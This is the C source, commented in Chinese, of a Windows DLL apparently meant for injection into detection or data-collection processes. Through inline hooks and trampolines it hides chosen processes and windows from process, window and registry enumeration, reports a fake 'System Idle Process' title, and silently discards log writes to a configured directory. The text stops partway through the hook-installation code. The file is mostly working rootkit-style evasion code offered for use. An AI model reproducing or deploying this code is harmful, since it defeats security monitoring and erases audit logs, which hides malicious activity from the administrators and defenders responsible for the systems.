// evasion_hook.c —— 注入到检测/采集进程，屏蔽它对我们进程与窗口的可见性
// 编译(MinGW): gcc -shared -O2 -static -o evasion_hook.dll evasion_hook.c -ladvapi32 -luser32 -lkernel32
// 注入: 在本控制台「API 与注入」页点击注入（自动释放内嵌 DLL 并生成 evasion_hook.ini）
//
// 拦截点：
//   NtQuerySystemInformation(SystemProcessInformation) → 过滤目标 PID
//   EnumWindows / EnumDesktopWindows                    → 过滤目标窗口
//   GetWindowTextW / GetForegroundWindow                → 返回诱饵 / 假装无前台
//   Process32FirstW / Process32NextW                    → 过滤目标 PID
//   RegQueryValueExW                                    → 过滤含目标 PID 串的值
//   WriteFile                                           → 吞掉写入 logdir 目录的日志
//
// 挂钩实现（安全版 inline hook + 跳板）：
//   1. 先解析 E9 / FF25 导入跳板，直接 hook 最终函数体（如 KernelBase!WriteFile）；
//   2. 用 x64 指令长度解码器按整条指令边界取 >=12 字节，绝不从半条指令切开；
//   3. 复制到目标附近（±1.75GB 内）分配的 trampoline，并对 RIP 相对 disp32 重定位；
//   4. trampoline 末尾 mov rax, base+N; jmp rax 跳回原函数剩余部分；
//      hook 内调用 oFunc(...) 走的是 trampoline，绝不会跳回 hook 造成无限递归；
//   5. 线程局部防重入 + Interlocked 防重复安装 + 配置每 2 秒双缓冲原子热重载。

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stddef.h>
#include <stdbool.h>

#define MAX_PIDS 64
#define HOOK_JMP_SIZE 14   // jmp qword ptr [rip+0] (6B) + imm64 (8B) = 14B（不改寄存器/栈/标志位）

static HMODULE g_hMod = NULL;
static volatile LONG g_installed = 0;
static volatile ULONGLONG g_lastCfgLoad = 0;
static volatile LONG g_cfgLoading = 0;
static __thread int g_in_hook = 0;

// SystemProcessInformation 固定类值 = 5
#define AC_SYSTEM_PROCESS_INFORMATION 5
typedef struct _AC_SYS_PROC_INFO {
    ULONG NextEntryOffset;
    ULONG NumberOfThreads;
    LARGE_INTEGER WorkingSetPrivateSize;
    ULONG HardFaultCount;
    ULONG NumberOfThreadsHighWatermark;
    ULONGLONG CycleTime;
    LARGE_INTEGER CreateTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER KernelTime;
    UNICODE_STRING ImageName;
    LONG BasePriority;
    HANDLE UniqueProcessId;
} AC_SYS_PROC_INFO, *PAC_SYS_PROC_INFO;

typedef char _AC_STATIC_ASSERT_PID_OFF[(offsetof(AC_SYS_PROC_INFO, UniqueProcessId) == 0x50) ? 1 : -1];

typedef struct _AC_CFG {
    DWORD pids[MAX_PIDS];
    LONG pidCount;
    wchar_t logDir[MAX_PATH];
} AC_CFG;

// 双缓冲配置槽 + 原子指针发布：读者每次进入钩子取一次快照指针，绝不会读到写了一半的数组
static AC_CFG g_cfgBuf[2];
static AC_CFG *volatile g_cfgCur = NULL;

// ---- 原始函数指针（全部指向 trampoline）----
typedef NTSTATUS (WINAPI *PFN_NtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef BOOL (WINAPI *PFN_EnumWindows)(WNDENUMPROC, LPARAM);
typedef BOOL (WINAPI *PFN_EnumDesktopWindows)(HDESK, WNDENUMPROC, LPARAM);
typedef int  (WINAPI *PFN_GetWindowTextW)(HWND, LPWSTR, int);
typedef int  (WINAPI *PFN_GetWindowTextLengthW)(HWND);
typedef HWND (WINAPI *PFN_GetForegroundWindow)(void);
typedef BOOL (WINAPI *PFN_Process32FirstW)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL (WINAPI *PFN_Process32NextW)(HANDLE, LPPROCESSENTRY32W);
typedef LONG (WINAPI *PFN_RegQueryValueExW)(HKEY, LPCWSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
typedef BOOL (WINAPI *PFN_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);

static PFN_NtQuerySystemInformation oNtQuerySystemInformation = NULL;
static PFN_EnumWindows           oEnumWindows = NULL;
static PFN_EnumDesktopWindows    oEnumDesktopWindows = NULL;
static PFN_GetWindowTextW        oGetWindowTextW = NULL;
static PFN_GetWindowTextLengthW  oGetWindowTextLengthW = NULL;
static PFN_GetForegroundWindow   oGetForegroundWindow = NULL;
static PFN_Process32FirstW       oProcess32FirstW = NULL;
static PFN_Process32NextW        oProcess32NextW = NULL;
static PFN_RegQueryValueExW      oRegQueryValueExW = NULL;
static PFN_WriteFile             oWriteFile = NULL;

static __inline AC_CFG *GetCfg(void) {
    AC_CFG *c = (AC_CFG *)g_cfgCur;
    return c ? c : &g_cfgBuf[0];
}

static bool IsTargetPidCfg(const AC_CFG *c, DWORD pid) {
    if (!c || pid == 0) return false;
    LONG n = c->pidCount;
    if (n < 0) n = 0;
    for (LONG i = 0; i < n && i < MAX_PIDS; i++)
        if (c->pids[i] == pid) return true;
    return false;
}

static bool IsTargetPid(DWORD pid) {
    return IsTargetPidCfg(GetCfg(), pid);
}

static bool IsTargetWindowCfg(const AC_CFG *c, HWND hwnd) {
    if (!hwnd) return false;
    DWORD pid = 0;
    GetWindowThreadProcessId(hwnd, &pid);
    return IsTargetPidCfg(c, pid);
}

static bool IsTargetWindow(HWND hwnd) {
    return IsTargetWindowCfg(GetCfg(), hwnd);
}

// 路径规范化：去首尾空白/引号、去 \\?\UNC\ 或 \\?\ 前缀、'/' 统一改 '\\'、去末尾多余反斜杠（根目录 C:\ 除外）
static void NormalizeDirPath(const wchar_t *in, wchar_t *out, size_t outc) {
    if (!out || outc == 0) return;
    out[0] = L'\0';
    if (!in) return;
    const wchar_t *s = in;
    while (*s == L' ' || *s == L'\t' || *s == L'"') s++;
    if (wcsncmp(s, L"\\\\?\\", 4) == 0) s += 4;  // 去 \\?\ 后若为 UNC\... 下面统一补成双反斜杠

    size_t n = 0;
    // 若原串是 \\?\UNC\server\share，s 现在指向 "UNC\server\share"，转为 "\\server\share"
    if (wcsncmp(s, L"UNC\\", 4) == 0 && n + 2 < outc) {
        out[n++] = L'\\';
        out[n++] = L'\\';
        s += 4;
    }
    while (*s && n + 1 < outc) {
        wchar_t ch = *s++;
        if (ch == L'"') continue;
        if (ch == L'/') ch = L'\\';
        out[n++] = ch;
    }
    while (n > 0 && (out[n - 1] == L' ' || out[n - 1] == L'\t')) n--;
    // 去末尾多余反斜杠：长度 > 3 可去；长度 == 3 且形如 X:\ 保留；长度 == 1 的根 "\" 保留
    while (n > 1 && out[n - 1] == L'\\') {
        if (n == 3 && out[1] == L':') break;
        n--;
    }
    out[n] = L'\0';
}

static void NormalizeFilePath(const wchar_t *in, wchar_t *out, size_t outc) {
    if (!out || outc == 0) return;
    out[0] = L'\0';
    if (!in) return;
    const wchar_t *s = in;
    if (wcsncmp(s, L"\\\\?\\", 4) == 0) s += 4;  // 去 \\?\ 后若为 UNC\... 下面统一补成双反斜杠

    size_t n = 0;
    if (wcsncmp(s, L"UNC\\", 4) == 0) {
        if (n + 2 < outc) { out[n++] = L'\\'; out[n++] = L'\\'; }
        s += 4;
    }
    while (*s && n + 1 < outc) {
        wchar_t ch = *s++;
        if (ch == L'/') ch = L'\\';
        out[n++] = ch;
    }
    out[n] = L'\0';
}

static bool PathInLogDir(const wchar_t *filePath, const wchar_t *dir) {
    if (!filePath || !dir || !dir[0]) return false;
    size_t dlen = wcslen(dir);
    if (dlen == 0 || dlen >= MAX_PATH) return false;
    if (_wcsnicmp(filePath, dir, dlen) != 0) return false;
    // dir 以 '\\' 结尾（根目录如 C:\ 或 \\server\share\）直接前缀命中即可
    if (dir[dlen - 1] == L'\\') return true;
    return filePath[dlen] == L'\\' || filePath[dlen] == L'\0';
}

static void LoadCfg(void) {
    if (!g_hMod) return;
    // 同一时刻只允许一个线程重载配置，避免并发写同一非活动槽位
    if (InterlockedCompareExchange(&g_cfgLoading, 1, 0) != 0) return;

    wchar_t ini[MAX_PATH] = {0};
    DWORD len = GetModuleFileNameW(g_hMod, ini, MAX_PATH);
    if (!len || len >= MAX_PATH) {
        InterlockedExchange(&g_cfgLoading, 0);
        return;
    }
    wchar_t *slash = wcsrchr(ini, L'\\');
    if (!slash) {
        InterlockedExchange(&g_cfgLoading, 0);
        return;
    }
    slash[1] = L'\0';
    wcscat_s(ini, MAX_PATH, L"evasion_hook.ini");

    wchar_t buf[2048] = {0};
    GetPrivateProfileStringW(L"cfg", L"pids", L"", buf, 2048, ini);
    DWORD tmp[MAX_PIDS];
    LONG n = 0;
    wchar_t *ctx = NULL;
    for (wchar_t *tok = wcstok_s(buf, L",", &ctx); tok && n < MAX_PIDS;
         tok = wcstok_s(NULL, L",", &ctx)) {
        while (*tok == L' ' || *tok == L'\t') tok++;
        int v = _wtoi(tok);
        if (v > 0) tmp[n++] = (DWORD)v;
    }
    wchar_t ld[MAX_PATH] = {0};
    wchar_t ldNorm[MAX_PATH] = {0};
    GetPrivateProfileStringW(L"cfg", L"logdir", L"", ld, MAX_PATH, ini);
    NormalizeDirPath(ld, ldNorm, MAX_PATH);

    AC_CFG *cur = GetCfg();
    int nextIdx = (cur == &g_cfgBuf[0]) ? 1 : 0;
    AC_CFG *dst = &g_cfgBuf[nextIdx];
    memset(dst->pids, 0, sizeof(dst->pids));
    if (n > 0) memcpy(dst->pids, tmp, sizeof(DWORD) * (size_t)n);
    dst->pidCount = n;
    wcsncpy_s(dst->logDir, MAX_PATH, ldNorm, _TRUNCATE);

    // 非活动槽填好后原子交换指针，所有读线程立刻看到一整份一致的新配置
    InterlockedExchangePointer((PVOID volatile *)&g_cfgCur, (PVOID)dst);
    InterlockedExchange(&g_cfgLoading, 0);
}

static void MaybeReloadCfg(void) {
    ULONGLONG now = GetTickCount64();
    ULONGLONG last = g_lastCfgLoad;
    if (now - last >= 2000ULL) {
        if (InterlockedCompareExchange64((volatile LONG64 *)&g_lastCfgLoad, (LONG64)now, (LONG64)last) == (LONG64)last) {
            LoadCfg();
        }
    }
}

// ---- EnumWindows 过滤 ----
typedef struct { WNDENUMPROC orig; LPARAM lp; } ENUMCTX;

static BOOL CALLBACK EnumFilterProc(HWND hwnd, LPARAM lp) {
    ENUMCTX *ctx = (ENUMCTX *)lp;
    if (!ctx || !ctx->orig) return FALSE;
    if (IsTargetWindow(hwnd)) return TRUE;
    return ctx->orig(hwnd, ctx->lp);
}

static BOOL WINAPI hkEnumWindows(WNDENUMPROC proc, LPARAM lp) {
    if (g_in_hook) return oEnumWindows(proc, lp);
    g_in_hook = 1;
    MaybeReloadCfg();
    ENUMCTX ctx = { proc, lp };
    BOOL r = oEnumWindows(EnumFilterProc, (LPARAM)&ctx);
    g_in_hook = 0;
    return r;
}

static BOOL WINAPI hkEnumDesktopWindows(HDESK desk, WNDENUMPROC proc, LPARAM lp) {
    if (g_in_hook) return oEnumDesktopWindows(desk, proc, lp);
    g_in_hook = 1;
    MaybeReloadCfg();
    ENUMCTX ctx = { proc, lp };
    BOOL r = oEnumDesktopWindows(desk, EnumFilterProc, (LPARAM)&ctx);
    g_in_hook = 0;
    return r;
}

static int WINAPI hkGetWindowTextW(HWND hwnd, LPWSTR buf, int maxc) {
    if (g_in_hook) return oGetWindowTextW(hwnd, buf, maxc);
    g_in_hook = 1;
    MaybeReloadCfg();
    int r;
    if (IsTargetWindow(hwnd)) {
        if (buf && maxc > 1) {
            wcsncpy_s(buf, (size_t)maxc, L"系统空闲进程", _TRUNCATE);
            r = (int)wcslen(buf);
        } else {
            if (buf && maxc == 1) buf[0] = L'\0';
            r = 0;
        }
    } else {
        r = oGetWindowTextW(hwnd, buf, maxc);
    }
    g_in_hook = 0;
    return r;
}

static int WINAPI hkGetWindowTextLengthW(HWND hwnd) {
    if (g_in_hook) return oGetWindowTextLengthW(hwnd);
    g_in_hook = 1;
    MaybeReloadCfg();
    int r = IsTargetWindow(hwnd) ? 6 : oGetWindowTextLengthW(hwnd);
    g_in_hook = 0;
    return r;
}

static HWND WINAPI hkGetForegroundWindow(void) {
    if (g_in_hook) return oGetForegroundWindow();
    g_in_hook = 1;
    MaybeReloadCfg();
    HWND h = oGetForegroundWindow();
    HWND r = (h && IsTargetWindow(h)) ? NULL : h;
    g_in_hook = 0;
    return r;
}

static BOOL WINAPI hkProcess32FirstW(HANDLE snap, LPPROCESSENTRY32W pe) {
    if (g_in_hook) return oProcess32FirstW(snap, pe);
    g_in_hook = 1;
    MaybeReloadCfg();
    BOOL r = FALSE;
    while (oProcess32FirstW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) { r = TRUE; break; }
    }
    g_in_hook = 0;
    return r;
}

static BOOL WINAPI hkProcess32NextW(HANDLE snap, LPPROCESSENTRY32W pe) {
    if (g_in_hook) return oProcess32NextW(snap, pe);
    g_in_hook = 1;
    MaybeReloadCfg();
    while (oProcess32NextW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) { g_in_hook = 0; return TRUE; }
    }
    g_in_hook = 0;
    return FALSE;
}

static LONG WINAPI hkRegQueryValueExW(HKEY hk, LPCWSTR name, LPDWORD res, LPDWORD type,
                                      LPBYTE data, LPDWORD cb) {
    if (g_in_hook) return oRegQueryValueExW(hk, name, res, type, data, cb);
    // 先置防重入标志再重载配置：LoadCfg 内部 GetPrivateProfileStringW 若走注册表重入本钩子会直接走原函数
    g_in_hook = 1;
    MaybeReloadCfg();
    LONG r = oRegQueryValueExW(hk, name, res, type, data, cb);
    AC_CFG *c = GetCfg();
    if (r == ERROR_SUCCESS && data && type && cb && *cb >= sizeof(wchar_t) &&
        (*type == REG_SZ || *type == REG_EXPAND_SZ) && c->pidCount > 0) {
        wchar_t *s = (wchar_t *)data;
        for (LONG i = 0; i < c->pidCount && i < MAX_PIDS; i++) {
            wchar_t num[16];
            wsprintfW(num, L"%lu", c->pids[i]);
            if (wcsstr(s, num)) {
                s[0] = L'\0';
                if (cb) *cb = sizeof(wchar_t);
                break;
            }
        }
    }
    g_in_hook = 0;
    return r;
}

static NTSTATUS WINAPI hkNtQuerySystemInformation(ULONG cls, PVOID buf, ULONG len, PULONG retLen) {
    NTSTATUS st = oNtQuerySystemInformation(cls, buf, len, retLen);
    if (g_in_hook) return st;
    if (st != 0 || cls != AC_SYSTEM_PROCESS_INFORMATION || !buf || len < 0x68) return st;

    g_in_hook = 1;
    MaybeReloadCfg();
    AC_CFG *c = GetCfg();
    if (c->pidCount <= 0) {
        g_in_hook = 0;
        return st;
    }

    // 在调用方缓冲区 [0, len) 内原地整块平移删除目标进程条目：
    // 所有非末条目的 NextEntryOffset 即该条目精确字节跨度；整体平移保持剩余条目的相对 NextEntryOffset 不变；
    // 支持任意多个连续位于头部/中间/尾部的目标 PID；同步更新 retLen 并清零腾出的尾部字节，无残留 PID。
    ULONG totalBytes = (retLen && *retLen >= 0x68 && *retLen <= len) ? *retLen : len;
    size_t off = 0;
    size_t prev_off = (size_t)-1;
    int guard = 0;
    PUCHAR base = (PUCHAR)buf;

    while (off + 0x58 <= totalBytes && guard++ < 8192) {
        ULONG nextOff = 0;
        memcpy(&nextOff, base + off, sizeof(ULONG));
        if (nextOff != 0 && (nextOff < 0x68 || (size_t)off + nextOff > totalBytes)) {
            break;  // 链结构异常保护，宁可停止过滤也不越界
        }
        ULONG_PTR pidVal = 0;
        memcpy(&pidVal, base + off + 0x50, sizeof(HANDLE));
        if (IsTargetPidCfg(c, (DWORD)pidVal)) {
            if (nextOff != 0) {
                size_t from = off + nextOff;
                size_t moveBytes = totalBytes - from;
                if (moveBytes > 0) memmove(base + off, base + from, moveBytes);
                memset(base + totalBytes - nextOff, 0, nextOff);
                totalBytes -= nextOff;
                continue;  // off 位置现在是下一个条目；prev_off 不变（若头部刚删 prev_off 仍为 -1）
            } else {
                // 最后一个条目也是目标：截断
                if (prev_off != (size_t)-1) {
                    memset(base + prev_off, 0, 4);
                    ULONG zeroOff = 0;
                    memcpy(base + prev_off, &zeroOff, sizeof(ULONG));
                }
                size_t tail = totalBytes - off;
                if (tail > 0) memset(base + off, 0, tail);
                totalBytes = off;
                break;
            }
        }
        prev_off = off;
        if (nextOff == 0) break;
        off += nextOff;
    }

    if (retLen && *retLen >= 0x68 && *retLen <= len) *retLen = totalBytes;
    g_in_hook = 0;
    return st;
}

static BOOL WINAPI hkWriteFile(HANDLE hFile, LPCVOID buf, DWORD n,
                               LPDWORD written, LPOVERLAPPED ov) {
    if (g_in_hook) return oWriteFile(hFile, buf, n, written, ov);
    g_in_hook = 1;
    MaybeReloadCfg();  // 始终调用：否则 logdir 从空配置热改为非空时永远不会重载
    AC_CFG *c = GetCfg();
    BOOL swallowed = FALSE;
    // 只吞同步（非 overlapped）写；异步重叠写直接放行避免调用方等不到完成事件而卡死
    if (!ov && c->logDir[0] && buf && n) {
        wchar_t path[MAX_PATH] = {0};
        DWORD len = GetFinalPathNameByHandleW(hFile, path, MAX_PATH, FILE_NAME_NORMALIZED);
        if (len > 0 && len < MAX_PATH) {
            wchar_t normPath[MAX_PATH] = {0};
            NormalizeFilePath(path, normPath, MAX_PATH);
            if (PathInLogDir(normPath, c->logDir)) {
                if (written) *written = n;
                swallowed = TRUE;
            }
        }
    }
    g_in_hook = 0;
    if (swallowed) return TRUE;
    return oWriteFile(hFile, buf, n, written, ov);
}

// ================= x64 指令长度解码器（表驱动） =================
#define C_MODRM   0x01
#define C_IMM8    0x02
#define C_IMM32   0x04   // imm16(若66前缀) 或 imm32（REX.W 时仍为 imm32 符号扩展）
#define C_BR32    0x08   // E8/E9：rel32 分支
#define C_BR8     0x10   // EB/Jcc短/LOOP：rel8 分支
#define C_MOV64   0x20   // B8..BF：REX.W 时 imm64，否则 imm32（66 时 imm16）
#define C_GRP3    0x40   // F6/F7：仅 reg 为 0/1（TEST）时带立即数

static unsigned char g_c1[256];
static unsigned char g_c2[256];
static int g_tables_ready = 0;

static void InitTables(void) {
    if (g_tables_ready) return;
    for (int i = 0; i < 256; i++) { g_c1[i] = 0; g_c2[i] = 0; }

    // AL/eAX 累加器立即数：04/05, 0C/0D, ..., 3C/3D
    for (int base = 0x00; base <= 0x38; base += 8) {
        g_c1[base + 0] = C_MODRM;
        g_c1[base + 1] = C_MODRM;
        g_c1[base + 2] = C_MODRM;
        g_c1[base + 3] = C_MODRM;
        g_c1[base + 4] = C_IMM8;
        g_c1[base + 5] = C_IMM32;
    }
    g_c1[0x62] = C_MODRM;
    g_c1[0x63] = C_MODRM;
    g_c1[0x68] = C_IMM32;
    g_c1[0x69] = C_MODRM | C_IMM32;
    g_c1[0x6A] = C_IMM8;
    g_c1[0x6B] = C_MODRM | C_IMM8;
    for (int i = 0x70; i <= 0x7F; i++) g_c1[i] = C_IMM8 | C_BR8;
    g_c1[0x80] = C_MODRM | C_IMM8;
    g_c1[0x81] = C_MODRM | C_IMM32;
    g_c1[0x82] = C_MODRM | C_IMM8;
    g_c1[0x83] = C_MODRM | C_IMM8;
    for (int i = 0x84; i <= 0x8F; i++) g_c1[i] = C_MODRM;
    g_c1[0xA8] = C_IMM8;
    g_c1[0xA9] = C_IMM32;
    for (int i = 0xB0; i <= 0xB7; i++) g_c1[i] = C_IMM8;
    for (int i = 0xB8; i <= 0xBF; i++) g_c1[i] = C_MOV64;
    g_c1[0xC0] = C_MODRM | C_IMM8;
    g_c1[0xC1] = C_MODRM | C_IMM8;
    g_c1[0xC6] = C_MODRM | C_IMM8;
    g_c1[0xC7] = C_MODRM | C_IMM32;
    for (int i = 0xD0; i <= 0xD3; i++) g_c1[i] = C_MODRM;
    g_c1[0xE8] = C_BR32 | C_IMM32;
    g_c1[0xE9] = C_BR32 | C_IMM32;
    g_c1[0xEB] = C_BR8 | C_IMM8;
    for (int i = 0xE0; i <= 0xE3; i++) g_c1[i] = C_BR8 | C_IMM8;
    g_c1[0xF6] = C_MODRM | C_GRP3;
    g_c1[0xF7] = C_MODRM | C_GRP3;
    for (int i = 0xFE; i <= 0xFF; i++) g_c1[i] = C_MODRM;

    // 0F 二位操作码
    for (int i = 0x80; i <= 0x8F; i++) g_c2[i] = C_IMM32 | C_BR32;
    g_c2[0x05] = g_c2[0x07] = g_c2[0x0B] = 0;
    for (int i = 0x30; i <= 0x37; i++) g_c2[i] = 0;
    g_c2[0x77] = 0;
    g_c2[0xA0] = g_c2[0xA1] = g_c2[0xA2] = 0;
    g_c2[0xA8] = g_c2[0xA9] = g_c2[0xAA] = 0;
    for (int i = 0xC8; i <= 0xCF; i++) g_c2[i] = 0;
    // 其余默认全部带 ModRM，先全置 C_MODRM 再覆盖上面的无 ModRM 项
    unsigned char defaults[256];
    for (int i = 0; i < 256; i++) defaults[i] = C_MODRM;
    defaults[0x05] = defaults[0x07] = defaults[0x0B] = 0;
    for (int i = 0x30; i <= 0x37; i++) defaults[i] = 0;
    defaults[0x77] = 0;
    defaults[0xA0] = defaults[0xA1] = defaults[0xA2] = 0;
    defaults[0xA8] = defaults[0xA9] = defaults[0xAA] = 0;
    for (int i = 0xC8; i <= 0xCF; i++) defaults[i] = 0;
    for (int i = 0x80; i <= 0x8F; i++) defaults[i] = C_IMM32 | C_BR32;
    for (int i = 0x70; i <= 0x73; i++) defaults[i] = C_MODRM | C_IMM8;
    defaults[0xA4] = defaults[0xAC] = defaults[0xBA] = C_MODRM | C_IMM8;
    defaults[0xC2] = defaults[0xC4] = defaults[0xC5] = defaults[0xC6] = C_MODRM | C_IMM8;
    // 0x38 / 0x3A 是三字节前缀，单独标记 0xFF 由解码函数处理
    defaults[0x38] = defaults[0x3A] = 0xFF;
    memcpy(g_c2, defaults, 256);
    g_tables_ready = 1;
}

typedef struct {
    int len;
    int rip_rel;
    int disp_off;
    int branch_rel;
    int call_rel32;  // 仅 E8 call rel32（可安全重定位 rel32；短跳 EB/Jcc 一律不碰）
} InsnInfo;

static int parse_modrm(const unsigned char *p, int i, int *reg_out,
                       int *rip_rel, int *disp_off) {
    unsigned char m = p[i];
    int mod = m >> 6;
    int reg = (m >> 3) & 7;
    int rm = m & 7;
    i++;
    if (mod != 3) {
        if (rm == 4) {
            unsigned char sib = p[i++];
            if (mod == 0 && (sib & 7) == 5) i += 4;  // SIB base=5 为绝对 disp32，不是 RIP 相对
        } else if (mod == 0 && rm == 5) {
            *rip_rel = 1;
            *disp_off = i;
            i += 4;
        }
        if (mod == 1) i += 1;
        else if (mod == 2) i += 4;
    }
    *reg_out = reg;
    return i;
}

static InsnInfo decode_insn(const unsigned char *p) {
    InsnInfo r = {0, 0, 0, 0, 0};
    InitTables();
    int i = 0;
    int p66 = 0, rex_w = 0, vex_map = 0;
    for (;;) {
        unsigned char b = p[i];
        if (b == 0x66) { p66 = 1; i++; }
        else if (b == 0xF0 || b == 0xF2 || b == 0xF3 || b == 0x2E || b == 0x36 ||
                 b == 0x3E || b == 0x26 || b == 0x64 || b == 0x65 || b == 0x67) {
            i++;
        } else if (b >= 0x40 && b <= 0x4F) {
            if (b & 8) rex_w = 1;
            i++;
        } else break;
        if (i > 14) return r;
    }

    unsigned char op = p[i++];
    unsigned cls = 0;
    int special_tail = 0;  // 0=普通, 1=C2, 2=C8, 3=CD

    if (op == 0xC5) {            // 2 字节 VEX
        i++;
        op = p[i++];
        vex_map = 1;
    } else if (op == 0xC4) {     // 3 字节 VEX
        vex_map = p[i] & 0x1F;
        i += 2;
        op = p[i++];
    }

    if (vex_map) {
        cls = C_MODRM;
        if (vex_map == 3 || op == 0x70 || op == 0x71 || op == 0x72 || op == 0x73 ||
            op == 0xC2 || op == 0xC4 || op == 0xC5 || op == 0xC6 || op == 0xA4 || op == 0xAC) {
            cls |= C_IMM8;
        }
    } else if (op == 0x0F) {
        unsigned char op2 = p[i++];
        cls = g_c2[op2];
        if (cls == 0xFF) {
            i++;  // op3
            cls = (op2 == 0x3A) ? (C_MODRM | C_IMM8) : C_MODRM;
        }
    } else {
        cls = g_c1[op];
        if (op == 0xC2) special_tail = 1;
        else if (op == 0xC8) special_tail = 2;
        else if (op == 0xCD) special_tail = 3;
    }

    int reg = 0, rip_rel = 0, disp_off = 0;
    if (cls & C_MODRM) {
        i = parse_modrm(p, i, &reg, &rip_rel, &disp_off);
        if (rip_rel) {
            r.rip_rel = 1;
            r.disp_off = disp_off;
        }
    }

    int imm_bytes = 0;
    if (special_tail == 1) imm_bytes = 2;
    else if (special_tail == 2) imm_bytes = 3;
    else if (special_tail == 3) imm_bytes = 1;
    else {
        if (cls & C_GRP3) {
            if (reg == 0 || reg == 1) imm_bytes += (op == 0xF6) ? 1 : (p66 ? 2 : 4);
        } else if (op == 0xE8 && !vex_map && cls == (C_BR32 | C_IMM32)) {
            // x64 E8 call 固定 rel32（不受 0x66 前缀影响）
            imm_bytes = 4;
            r.call_rel32 = 1;
        } else {
            if (cls & C_IMM8) imm_bytes += 1;
            if (cls & C_IMM32) imm_bytes += p66 ? 2 : 4;
        }
        if (cls & C_MOV64) {
            if (p66) imm_bytes += 2;
            else if (rex_w) imm_bytes += 8;
            else imm_bytes += 4;
        }
    }

    if (cls & (C_BR32 | C_BR8)) r.branch_rel = 1;
    r.len = i + imm_bytes;
    if (r.len <= 0 || r.len > 15) {
        r.len = 0;
        return r;
    }
    return r;
}

// ================= Inline Hook + Trampoline 安装 =================

static void EmitJump64(unsigned char *dst, const void *target) {
    dst[0] = 0xFF; dst[1] = 0x25;
    dst[2] = 0; dst[3] = 0; dst[4] = 0; dst[5] = 0;
    *(const void **)(dst + 6) = target;
}

static void *ResolveThunk(void *fn) {
    unsigned char *p = (unsigned char *)fn;
    for (int hop = 0; hop < 8; hop++) {
        if (p[0] == 0xE9) {
            LONG rel = *(LONG *)(p + 1);
            p = p + 5 + rel;
        } else if (p[0] == 0xFF && p[1] == 0x25) {
            LONG disp = *(LONG *)(p + 2);
            p = *(unsigned char **)(p + 6 + disp);
        } else if (p[0] == 0x48 && p[1] == 0xFF && p[2] == 0x25) {
            LONG disp = *(LONG *)(p + 3);
            p = *(unsigned char **)(p + 7 + disp);
        } else {
            break;
        }
        if (!p) return fn;
    }
    return p;
}

static void *AllocNear(const void *target, SIZE_T size) {
    const ULONG_PTR delta_max = 0x78000000ULL;  // < ±2GB（disp32 安全范围 2GB 留余量）
    ULONG_PTR target_addr = (ULONG_PTR)target;
    ULONG_PTR lo_limit = target_addr > delta_max ? target_addr - delta_max : 0x10000ULL;
    ULONG_PTR hi_limit = target_addr + delta_max;
    if (hi_limit < target_addr) hi_limit = ~0ULL - 0x10000ULL;

    MEMORY_BASIC_INFORMATION mbi;
    // 方向 0：从 target 向上查；方向 1：从 target 向下查。整块跳过非空闲区域
    for (int dir = 0; dir < 2; dir++) {
        ULONG_PTR cur = dir == 0
            ? ((target_addr + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL)
            : (target_addr & ~(ULONG_PTR)0xFFFFULL);
        for (int guard = 0; guard < 65536; guard++) {
            if (dir == 0 && cur >= hi_limit) break;
            if (dir == 1 && cur <= lo_limit) break;
            if (cur < 0x10000ULL) break;
            if (!VirtualQuery((LPCVOID)cur, &mbi, sizeof(mbi))) break;

            if (mbi.State == MEM_FREE) {
                ULONG_PTR rstart = ((ULONG_PTR)mbi.BaseAddress + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL;
                ULONG_PTR rend = (ULONG_PTR)mbi.BaseAddress + mbi.RegionSize;
                if (rstart < cur) rstart = cur;
                if (rstart + size <= rend) {
                    LPVOID p = VirtualAlloc((LPVOID)rstart, size, MEM_RESERVE | MEM_COMMIT,
                                            PAGE_EXECUTE_READWRITE);
                    if (p) {
                        LONG_PTR d = (LONG_PTR)((ULONG_PTR)p - (LONG_PTR)target_addr);
                        if (d >= -0x7FFF0000LL && d <= 0x7FFF0000LL) return p;
                        VirtualFree(p, 0, MEM_RELEASE);
                    }
                }
                cur = (rend + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL;
            } else {
                if (dir == 0) {
                    cur = (((ULONG_PTR)mbi.BaseAddress + mbi.RegionSize) + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL;
                } else {
                    ULONG_PTR rb = (ULONG_PTR)mbi.BaseAddress;
                    cur = rb > 0x10000ULL ? (rb - 0x10000ULL) : 0;
                }
            }
        }
    }
    return NULL;
}

// 先准备 trampoline 与描述符，再在挂起其它线程的极短窗口内原子提交补丁
typedef struct {
    unsigned char *base;
    unsigned char *tramp;
    int n;
    void *hook_fn;
    void **orig_slot;
} HookItem;

static int PrepareHook(HookItem *it, const char *dll, const char *func, void *hook_fn, void **orig_slot) {
    HMODULE mod = GetModuleHandleA(dll);
    if (!mod) mod = LoadLibraryA(dll);
    if (!mod) return 0;
    void *exported = (void *)GetProcAddress(mod, func);
    if (!exported) return 0;
    unsigned char *base = (unsigned char *)ResolveThunk(exported);
    if (!base) return 0;

    int n = 0;
    for (int cnt = 0; cnt < 16 && n < HOOK_JMP_SIZE; cnt++) {
        InsnInfo ii = decode_insn(base + n);
        if (ii.len <= 0 || (ii.branch_rel && !ii.call_rel32)) return 0;
        n += ii.len;
    }
    if (n < HOOK_JMP_SIZE || n > 64) return 0;

    unsigned char *tramp = (unsigned char *)AllocNear(base, n + 16);
    if (!tramp) return 0;

    int off = 0;
    while (off < n) {
        InsnInfo ii = decode_insn(base + off);
        if (ii.len <= 0) { VirtualFree(tramp, 0, MEM_RELEASE); return 0; }
        memcpy(tramp + off, base + off, ii.len);
        if (ii.rip_rel) {
            LONG old_disp = *(LONG *)(base + off + ii.disp_off);
            LONG_PTR abs_target = (LONG_PTR)(base + off + ii.len) + (LONG_PTR)old_disp;
            LONG_PTR new_disp = abs_target - (LONG_PTR)(tramp + off + ii.len);
            if (new_disp < -2147483648LL || new_disp > 2147483647LL) {
                VirtualFree(tramp, 0, MEM_RELEASE);
                return 0;
            }
